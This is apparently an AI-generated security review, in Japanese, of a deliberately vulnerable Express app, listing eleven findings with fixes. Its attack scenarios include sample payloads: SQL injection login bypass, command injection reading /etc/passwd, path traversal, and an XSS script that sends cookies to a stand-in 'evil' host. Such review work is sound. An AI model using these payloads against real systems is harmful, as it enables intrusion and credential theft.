# Security review: vulnerable-app

- Date: 2026-12-14T12:55:53.817Z
- Model: claude-opus-5-5
- Findings: 11

## Summary

server.js はセキュリティ上の欠陥が深刻です。認証なしで悪用できる重大な脆弱性が複数あります（SQLインジェクション、OSコマンドインジェクション、パストラバーサル）。ほかにも反射型XSS、IDOR、オープンリダイレクトがあります。さらに、ハードコードされた秘密情報、MD5によるパスワードハッシュ、推測可能で保護属性のないセッションCookie、平文パスワードのログ出力が見つかりました。このままではリモートからのサーバー乗っ取りやデータの大量漏えいにつながるため、本番環境には絶対にデプロイしないでください。

| Severity | Count |
|---|---|
| 🟥 critical | 3 |
| 🟧 high | 3 |
| 🟨 medium | 4 |
| 🟦 low | 1 |
| ⬜ info | 0 |

## Findings

| # | Severity | Issue | Location | CWE |
|---|---|---|---|---|
| 1 | 🟥 critical | ログイン処理のSQLインジェクション | `server.js:21-22` | CWE-89 |
| 2 | 🟥 critical | 推測可能・改ざん可能なセッションCookie | `server.js:24` | CWE-565 |
| 3 | 🟥 critical | /ping のOSコマンドインジェクション | `server.js:48` | CWE-78 |
| 4 | 🟧 high | MD5によるパスワードハッシュ | `server.js:20` | CWE-916 |
| 5 | 🟧 high | ユーザープロフィールAPIのIDOR／認証欠如 | `server.js:40-43` | CWE-639 |
| 6 | 🟧 high | /files のパストラバーサル | `server.js:53-54` | CWE-22 |
| 7 | 🟨 medium | ハードコードされた秘密情報 | `server.js:14-15` | CWE-798 |
| 8 | 🟨 medium | ログイン後のオープンリダイレクト | `server.js:25` | CWE-601 |
| 9 | 🟨 medium | 平文パスワードのログ出力 | `server.js:27` | CWE-532 |
| 10 | 🟨 medium | /search の反射型XSS | `server.js:36` | CWE-79 |
| 11 | 🟦 low | CSRF対策の欠如 | `server.js:18-25` | CWE-352 |

### 1. ログイン処理のSQLインジェクション

**🟥 critical** · confidence: high · CWE-89 · A03:2021 Injection · `server.js:21-22`

**Problem:** username を文字列連結でSQL文に直接埋め込んでいます。そのため、攻撃者がクエリの構造を自由に書き換えられます。

**Attack scenario:** username に `admin' --` を送ると、パスワード条件がコメントアウトされ、admin として認証を回避できます。UNION を使ってDBの内容を抜き出すこともできます。

**Fix:**

プレースホルダを使ったパラメータ化クエリにしてください。例: db.get("SELECT * FROM users WHERE username = ?", [username], ...) でユーザーを取得し、パスワードは bcrypt.compare などで検証します。

### 2. 推測可能・改ざん可能なセッションCookie

**🟥 critical** · confidence: high · CWE-565 · A07:2021 Identification and Authentication Failures · `server.js:24`

**Problem:** セッションCookieの値がユーザーIDそのもので、署名もありません。HttpOnly/Secure/SameSite 属性も付いていません。

**Attack scenario:** 攻撃者が Cookie を session=1 と書き換えるだけで、任意のユーザー（管理者など）になりすませます。

**Fix:**

express-session などで暗号学的に安全なランダムIDを発行し、サーバー側で管理してください。Cookie には { httpOnly: true, secure: true, sameSite: 'lax' } を指定します。

### 3. /ping のOSコマンドインジェクション

**🟥 critical** · confidence: high · CWE-78 · A03:2021 Injection · `server.js:48`

**Problem:** req.query.host をシェルコマンドに連結し、exec で実行しています。認証なしで任意のコマンドが実行できます。

**Attack scenario:** `/ping?host=127.0.0.1;cat /etc/passwd` や、リバースシェルを起動するペイロードを送ると、サーバーを完全に乗っ取れます。

**Fix:**

シェルを経由しない execFile('ping', ['-c','1', host]) を使ってください。あわせて host を IP アドレスまたはホスト名の厳密な正規表現で検証し、エンドポイントに認証をかけます。

### 4. MD5によるパスワードハッシュ

**🟧 high** · confidence: high · CWE-916 · A02:2021 Cryptographic Failures · `server.js:20`

**Problem:** ソルトなしの高速ハッシュ（MD5）でパスワードを保存・比較しています。

**Attack scenario:** DBが漏えいした場合（パストラバーサルで app.db を取得するなど）、レインボーテーブルやGPUを使った総当たりで、パスワードがほぼ即座に復元されます。

**Fix:**

bcrypt、scrypt、argon2 などの低速でソルト付きのハッシュ関数を使ってください。例: await bcrypt.hash(password, 12) / bcrypt.compare()。

### 5. ユーザープロフィールAPIのIDOR／認証欠如

**🟧 high** · confidence: high · CWE-639 · A01:2021 Broken Access Control · `server.js:40-43`

**Problem:** 認証も認可チェックもなく、任意のIDのユーザーのメールアドレスや住所を取得できます。

**Attack scenario:** 攻撃者が /api/users/1, 2, 3... と順に取得するだけで、全ユーザーの個人情報を大量に収集できます。

**Fix:**

認証ミドルウェアを追加し、要求者のIDが :id と一致する（または管理者権限がある）ことを確認してから返してください。

### 6. /files のパストラバーサル

**🟧 high** · confidence: high · CWE-22 · A01:2021 Broken Access Control · `server.js:53-54`

**Problem:** path.join にユーザー入力をそのまま渡しているため、`../` で uploads ディレクトリの外にあるファイルを読み取れます。

**Attack scenario:** `/files?name=../app.db` や `../../../../etc/passwd` を要求すると、DB本体（パスワードハッシュを含む）やシステムファイルを取得できます。

**Fix:**

解決後のパスを path.resolve で求め、uploads ディレクトリ配下にあるかを確認してください。例: const base = path.resolve(__dirname,'uploads'); const p = path.resolve(base, name); if (!p.startsWith(base + path.sep)) return res.status(400).end(); あるいは path.basename(name) に限定し、ファイル名を許可リストで照合します。

### 7. ハードコードされた秘密情報

**🟨 medium** · confidence: high · CWE-798 · A07:2021 Identification and Authentication Failures · `server.js:14-15`

**Problem:** JWT署名鍵（推測しやすい値）と決済APIキーがソースコードに直接埋め込まれています。

**Attack scenario:** リポジトリやソースが漏えいすると、JWTの偽造や決済APIの不正利用が可能になります。'supersecret123' は辞書攻撃でも簡単に当てられます。

**Fix:**

process.env.JWT_SECRET などの環境変数か、シークレットマネージャから読み込んでください。JWT_SECRET には十分に長いランダム値を使います。すでにコミット済みのキーはローテーションしてください。

### 8. ログイン後のオープンリダイレクト

**🟨 medium** · confidence: high · CWE-601 · A01:2021 Broken Access Control · `server.js:25`

**Problem:** req.query.next を検証せずにリダイレクト先として使っています。

**Attack scenario:** `/login?next=https://evil.example` のリンクを使い、ログイン直後のユーザーをフィッシングサイトへ誘導できます。

**Fix:**

next は '/' で始まり、'//' や '/\\' で始まらない相対パスだけを許可してください。もしくは許可リストで照合します。

### 9. 平文パスワードのログ出力

**🟨 medium** · confidence: high · CWE-532 · A09:2021 Security Logging and Monitoring Failures · `server.js:27`

**Problem:** ログイン失敗時に、入力されたパスワードを平文でログに書き出しています。打ち間違えた本物のパスワードも含まれます。

**Attack scenario:** ログを閲覧できる内部者や、ログ基盤を侵害した攻撃者が、ユーザーのパスワード（ほかのサービスで使い回しているものを含む）を入手できます。

**Fix:**

パスワードはログに出力しないでください。console.log('Failed login', { username }) のように、必要最小限の情報だけを記録します。

### 10. /search の反射型XSS

**🟨 medium** · confidence: high · CWE-79 · A03:2021 Injection · `server.js:36`

**Problem:** クエリパラメータ q をエスケープせずにHTMLへ埋め込んでいます。

**Attack scenario:** `/search?q=<script>fetch('//evil/?c='+document.cookie)</script>` というリンクを被害者に踏ませると、セッションCookie（HttpOnly 未設定）を盗めます。

**Fix:**

出力時にHTMLエスケープしてください（例: escape-html ライブラリ）。または自動エスケープするテンプレートエンジンを使い、CSPヘッダも設定します。

### 11. CSRF対策の欠如

**🟦 low** · confidence: medium · CWE-352 · A01:2021 Broken Access Control · `server.js:18-25`

**Problem:** Cookieでセッションを管理しているのに、CSRFトークンも SameSite 属性もありません。

**Attack scenario:** 外部サイトから攻撃者のアカウントでログインさせる「ログインCSRF」により、被害者の操作を攻撃者のアカウント上で記録させることができます。

**Fix:**

Cookie に SameSite=Lax/Strict を設定し、状態を変更するリクエストにはCSRFトークン（csrf-sync など）を導入してください。

---
_Generated by secreview with Claude. AI findings can be wrong: verify each one before acting._
